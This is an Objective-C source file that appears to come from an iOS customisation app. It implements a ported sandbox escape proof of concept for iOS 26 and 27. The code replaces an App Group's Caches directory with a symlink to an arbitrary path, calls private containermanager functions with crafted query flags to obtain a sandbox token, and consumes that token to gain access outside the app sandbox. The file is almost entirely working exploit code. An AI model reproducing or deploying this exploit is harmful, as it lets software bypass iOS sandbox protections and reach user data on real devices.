//
//  WorseQueryBridge.m
//  TendiesMaker
//
//  worse_query - A sandbox escape PoC for iOS 26 and 27, again.
//  Copyright (C) 2026 Taj C (forcequit)
//
//  This program is free software: you can redistribute it and/or modify
//  it under the terms of the GNU General Public License as published by
//  the Free Software Foundation, either version 3 of the License, or
//  (at your option) any later version.
//
//  This program is distributed in the hope that it will be useful,
//  but WITHOUT ANY WARRANTY; without even the implied warranty of
//  MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
//  GNU General Public License for more details.
//
//  You should have received a copy of the GNU General Public License
//  along with this program.  If not, see <https://www.gnu.org/licenses/>.
//
//  Ported from forcequitOS/worse_query (worse_query.m). The symlink stages the
//  App Group Library/Caches path for containermanagerd. A nonnegative consume
//  result is an extension handle, NOT proof that the target is accessible;
//  check the requested operation (and restore Caches) before reporting success.
//

#import "WorseQueryBridge.h"
#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <xpc/xpc.h>
#include <sys/stat.h>
#include <unistd.h>

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);

// FileManager's recursive remove destroys real App Group cache files; do not use it
// on Caches. Only unlink our symlink, then restore the prior directory when possible.
static BOOL WQCleanSymlink(NSString *group) {
    NSFileManager *files = [NSFileManager defaultManager];
    if (group.length == 0) return NO;
    NSURL *root = [files containerURLForSecurityApplicationGroupIdentifier:group];
    if (root == nil) return NO;
    NSString *library = [[root URLByAppendingPathComponent:@"Library"] path];
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    NSString *backup = [library stringByAppendingPathComponent:@"Caches.wq_backup"];
    struct stat st;
    if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
        if (unlink(caches.fileSystemRepresentation) != 0) return NO;
    }
    BOOL backupExists = lstat(backup.fileSystemRepresentation, &st) == 0;
    BOOL cachesExists = lstat(caches.fileSystemRepresentation, &st) == 0;
    if (backupExists && !cachesExists) {
        return [files moveItemAtPath:backup toPath:caches error:nil] == YES;
    }
    if (!backupExists && !cachesExists) {
        return [files createDirectoryAtPath:caches withIntermediateDirectories:NO attributes:nil error:nil];
    }
    return !cachesExists;
}

static BOOL WQInstallSymlink(NSString *group, NSString *target) {
    NSFileManager *files = [NSFileManager defaultManager];
    if (group.length == 0) return NO;
    NSURL *root = [files containerURLForSecurityApplicationGroupIdentifier:group];
    if (root == nil || target.UTF8String == NULL) return NO;
    NSString *library = [[root URLByAppendingPathComponent:@"Library"] path];
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    NSString *backup = [library stringByAppendingPathComponent:@"Caches.wq_backup"];
    if (![files createDirectoryAtPath:library withIntermediateDirectories:YES attributes:nil error:nil]) return NO;
    WQCleanSymlink(group);
    struct stat st;
    if (lstat(caches.fileSystemRepresentation, &st) == 0) {
        if (!S_ISLNK(st.st_mode) && !S_ISDIR(st.st_mode)) return NO;
        if (lstat(backup.fileSystemRepresentation, &st) == 0) {
            if (S_ISLNK(st.st_mode) && unlink(backup.fileSystemRepresentation) != 0) return NO;
            else if (!S_ISLNK(st.st_mode)) return NO; // Never overwrite a directory backup.
        }
        if (![files moveItemAtPath:caches toPath:backup error:nil]) return NO;
    }
    if (![files createSymbolicLinkAtPath:caches withDestinationPath:target error:nil]) {
        WQCleanSymlink(group);
        return NO;
    }
    return YES;
}

BOOL wq_group_available(NSString *group) {
    if (group.length == 0) return NO;
    NSURL *groupRoot = [[NSFileManager defaultManager] containerURLForSecurityApplicationGroupIdentifier:group];
    return groupRoot != nil;
}

int64_t wq_acquire(NSString *target, NSString *group, BOOL altFlags, BOOL createDir) {
    if (target.length == 0 || group.length == 0) return -1;

    // Check that the target exists unless we are allowed to create it.
    if (!createDir) {
        struct stat st;
        if (lstat(target.fileSystemRepresentation, &st) != 0) return -255;
    }

    // An App Group identifier that this app is entitled to is required.
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier:group];
    if (groupRoot == nil) return -1;

    // Resolve containermanager functions.
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2;

    container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
    container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
    container_query_set_identifiers_fn query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
    container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
    container_copy_sandbox_token_fn copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    sandbox_extension_consume_fn consume_extension = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!query_create || !query_set_class || !query_set_group_identifiers || !query_set_flags || !query_set_part || !query_get_single_result || !query_free || !copy_sandbox_token || !consume_extension) {
        dlclose(mgr);
        return -2;
    }

    // Create the query.
    void *query = query_create();
    if (!query) {
        dlclose(mgr);
        return -3;
    }

    // Set up the query: class 7 is App Group, part 3 is Library/Caches.
    xpc_object_t identifier = xpc_string_create(group.UTF8String);
    if (!identifier) {
        query_free(query);
        dlclose(mgr);
        return -3;
    }
    query_set_class(query, 7);
    query_set_group_identifiers(query, identifier);
    query_set_part(query, 3);
    if (altFlags) {
        query_set_flags(query, 0x0000000800000000ULL);
    } else {
        query_set_flags(query, 0x0000008000000000ULL);
    }

    // There is no recoverable result to return while the App Group is still swapped.
    if (!WQInstallSymlink(group, target)) {
        query_free(query);
        // ARC owns Objective-C XPC objects; release manually only otherwise.
#if !OS_OBJECT_USE_OBJC || !__has_feature(objc_arc)
        xpc_release(identifier);
#endif
        dlclose(mgr);
        return -4;
    }

    // Send the query over.
    void *result = query_get_single_result(query);
    // ARC owns Objective-C XPC objects; release manually only otherwise.
#if !OS_OBJECT_USE_OBJC || !__has_feature(objc_arc)
    xpc_release(identifier);
#endif
    if (!result) {
        // container_query_get_last_error is optional; never report absence of a
        // result alone as a denied entitlement or a patched vulnerability.
        query_free(query);
        dlclose(mgr);
        WQCleanSymlink(group);
        return -5;
    }
    char *token = copy_sandbox_token(result);
    if (!token) {
        query_free(query);
        dlclose(mgr);
        (void)WQCleanSymlink(group);
        return -6;
    }

    // -5 is no result. -6 is either a NULL token or consume returning negative.
    // Do not turn a negative consume result into another code or a policy verdict.
    int64_t handle = consume_extension(token);
    query_free(query);
    free(token);
    dlclose(mgr);
    BOOL cleaned = WQCleanSymlink(group);
    if (!cleaned && handle >= 0) {
        // Do not hand back a usable-looking lease while the App Group still needs repair.
        wq_release(handle);
        return -6;
    }
    return handle;
}

void wq_release(int64_t handle) {
    if (handle < 0) return;
    sandbox_extension_release_fn release_extension = (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) release_extension(handle);
}
